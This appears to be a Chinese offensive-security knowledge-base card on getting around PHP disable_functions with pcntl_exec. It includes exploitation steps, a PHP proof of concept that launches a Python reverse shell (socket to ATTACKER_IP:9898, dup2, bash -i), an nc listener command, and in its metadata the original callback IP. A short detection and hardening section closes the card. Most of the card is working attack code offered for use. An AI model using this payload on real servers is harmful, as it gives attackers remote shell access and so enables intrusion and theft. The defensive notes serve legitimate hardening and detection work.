---
id: web-php-rce-disable-functions-pcntl-exec-python-reverse-shell
title: PHP disable_functions 绕过：pcntl_exec 在当前进程空间用 execve 执行指定程序，pcntl_exec('/usr/bin/python', ['-c', '…socket 反弹 shell…']) 直接拉起 python 反弹 shell（需 pcntl 扩展，PHP 4.2+）
type: scenario
domain: web
path: web/php/rce
technique: php-disable-functions-pcntl-exec-exec-program-reverse-shell
tags:
- php
- rce
- disable-functions
- pcntl
- pcntl-exec
- bypass
- reverse-shell
- linux
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1313
  verified_at: '2026-12-15T22:48:52+08:00'
  notes: 已对照原文全文与8张截图核对：pcntl_exec("/usr/bin/python",array('-c','...socket...132.232.75.90:9898...dup2...subprocess.call(["/bin/bash","-i"])')) payload 与截图07逐字一致、截图08 nc -lvp 9898 收到交互 shell、版本要求 PHP 4>=4.2.0/PHP 5 与原文一致；原文其余三节(COM组件、ImageMagick、LD_PRELOAD+mail)未在本卡(为其他已有卡主题)。未本地复现。
url: /docs/web/php/rce/web-php-rce-disable-functions-pcntl-exec-python-reverse-shell/
draft: false
kb_aliases:
- pcntl_exec 绕过 disable_functions
- pcntl_exec 反弹 shell
- pcntl 扩展绕过禁用函数
- PHP pcntl_exec 命令执行
- pcntl_exec python
- disable_functions pcntl_exec
---

## 一句话结论

`disable_functions` 通常只禁 `system/exec/shell_exec/passthru/popen/proc_open` 等常规命令函数，却漏掉 Linux 下 pcntl 扩展提供的 `pcntl_exec()`（PHP 4 >= 4.2.0、PHP 5 支持）。只要 pcntl 扩展已启用且 `pcntl_exec` 未被禁，webshell 里 `pcntl_exec("/usr/bin/python", array('-c', '…'))` 就能把指定程序（带参数数组）加载进当前进程空间执行——例如用 python 做 socket 连接 + dup2 + `subprocess.call(["/bin/bash","-i"])` 直接反弹交互式 shell，无需被禁的命令执行函数即可恢复命令执行。原文即用此在真实站点拿到 shell。

## 原理

- **disable_functions 的粒度**：它按函数名禁用 PHP 函数；管理员常列 `system/exec/shell_exec/passthru/popen/proc_open` 等常规命令函数，却容易漏掉同为执行能力的 `pcntl_exec()`（属于 pcntl 扩展，Linux 下可启用）。
- **pcntl_exec 语义**：`pcntl_exec(string $path, array $args = [], array $env = [])` 在当前进程空间执行指定程序（替换当前进程映像，相当于 fork 后的 execve）——它直接接受程序路径与 argv 数组，不经过 PHP 的命令执行函数封装，因此只要该函数本身没被禁，disable_functions 对 system 等的禁用就形同虚设。
- **配合解释器补全能力**：`pcntl_exec("/usr/bin/python", array('-c', '<python 代码>'))` 以 python 作为程序执行；python 代码里 `socket.socket(AF_INET, SOCK_STREAM)` connect 攻击者端口 → `os.dup2(s.fileno(), 0/1/2)` 重定向标准流 → `subprocess.call(["/bin/bash","-i"])` 起交互式 bash。原文 payload 连 `132.232.75.90:9898`，监听端 `nc -lvp 9898` 收到交互 shell（截图）。同理也可传 `/bin/bash`、`/usr/bin/perl` 等。
- **为何有效**：pcntl_exec 以 execve 机制启动任意本地程序，等价于 PHP 层“执行任意程序”原语；前提仅是扩展存在且函数未被禁。它属于常被忽略的“漏网函数”——原文说有真实站点即是如此拿下。
- **边界**：需 Linux 且 pcntl 扩展启用（phpinfo 可见 pcntl）；php.ini 的 disable_functions 未列 `pcntl_exec`；目标有可用解释器（/usr/bin/python 等）；pcntl_exec 会替换当前进程映像，一般直接用来弹 shell，之后不能继续在请求流里返回。

## 触发条件

- 目标为 Linux PHP 环境，pcntl 扩展已启用（PHP 4 >= 4.2.0 / PHP 5 支持）；
- `disable_functions` 禁用了 system/exec/popen 等，但未禁 `pcntl_exec`；
- 已获得 webshell/代码执行点可调用 PHP 函数；
- 目标存在可用解释器（/usr/bin/python、/bin/bash 等）且可向攻击者建立回连网络。

## 利用步骤

1. 读 phpinfo() 或测试：确认 pcntl 扩展启用、disable_functions 里没有 `pcntl_exec`。
2. 准备反弹 shell 的 python 单行代码（socket connect + dup2 + `subprocess.call(["/bin/bash","-i"])`）。
3. 在 webshell 执行：`pcntl_exec("/usr/bin/python", array('-c', 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM,socket.SOL_TCP);s.connect(("ATTACKER_IP",9898));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'));`
4. 攻击机 `nc -lvp 9898` 监听，收到交互式 shell。

## PoC

```php
<?php
pcntl_exec("/usr/bin/python", array('-c', 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM,socket.SOL_TCP);s.connect(("ATTACKER_IP",9898));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'));
?>
```

```bash
# 攻击机监听
nc -lvp 9898
```

（原文回连地址为 132.232.75.90:9898；此处以 ATTACKER_IP 代。）

## 变体与关联

- **变体**：path 可换 `/bin/bash`（配 `-i`）、`/usr/bin/perl` 等；也可用 pcntl_exec 直接执行控参程序。Windows 无 pcntl 扩展，不适用。
- **关联**：[[web-php-rce-disable-functions-ld-preload]]、[[web-php-rce-disable-functions-ffi-cdef-system]]、[[web-php-rce-disable-functions-windows-com-wscript-shell]]（同主题其他漏网函数/扩展绕过）、[[web-php-rce-php7-backtrace-uaf-disable-functions-bypass]]。
- **边界**：pcntl 扩展未启用或 pcntl_exec 被禁即失效；pcntl_exec 替换当前进程映像，不适合在请求流程内继续返回。

## 检测与防御

- **修复/加固**：disable_functions 把 `pcntl_exec`（及 pcntl 系列其它危险函数）一并禁用；不需要 pcntl 扩展就不装；确保 php 目录级/各 SAPI 配置都覆盖。
- **检测**：webshell 行为中出现 `pcntl_exec` 调用；进程被替换为 `python -c`（含 socket 连接）、`bash -i` 等，EDR/auditd 监控 execve argv 含反连地址；`nc` 监听连接。
- **审计**：检查 phpinfo 中 disable_functions 是否遗漏 pcntl_exec、dl、imap_open、putenv、mail 等。
